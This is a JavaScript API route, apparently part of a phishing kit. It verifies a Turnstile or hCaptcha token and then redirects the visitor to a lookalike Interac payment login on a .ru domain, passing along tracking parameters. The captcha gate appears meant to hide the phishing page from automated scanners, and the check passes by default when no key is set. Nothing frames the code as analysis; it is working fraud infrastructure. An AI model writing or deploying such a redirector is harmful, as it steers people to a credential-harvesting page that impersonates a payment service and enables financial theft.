import axios from 'axios';

export default async function handler(req, res) {
const { lht, asc, omn, token, type = 'turnstile' } = req.query;

if (!token) {
return res.status(400).json({ error: 'Token is required' });
}

const siteKey = process.env.CAPTCHA_SITE_KEY;
const secretKey = process.env.CAPTCHA_SECRET_KEY;

let isValid = false;

if (type === 'turnstile' && secretKey) {
try {
const response = await axios.post('https://challenges.cloudflare.com/turnstile/v0/siteverify', null, {
params: {
secret: secretKey,
response: token
}
});
isValid = response.data.success;
} catch (error) {
console.error('Turnstile verification error:', error.message);
}
} else if (type === 'hcaptcha' && secretKey) {
try {
const response = await axios.post('https://hcaptcha.com/siteverify', null, {
params: {
secret: secretKey,
response: token
}
});
isValid = response.data.success;
} catch (error) {
console.error('hCaptcha verification error:', error.message);
}
} else {
isValid = true;
}

if (!isValid) {
return res.status(403).json({ error: 'Captcha verification failed' });
}

const baseUrl = 'https://login.interacpayment025sqlauth.ru?LKiyci-tHhhN-Q=eHZheXU=';
const params = new URLSearchParams();

if (lht) params.append('lht', lht);
if (asc) params.append('asc', asc);
if (omn) params.append('omn', omn);

const finalUrl = params.toString() ? ${baseUrl}&${params.toString()} : baseUrl;

res.redirect(302, finalUrl);
}
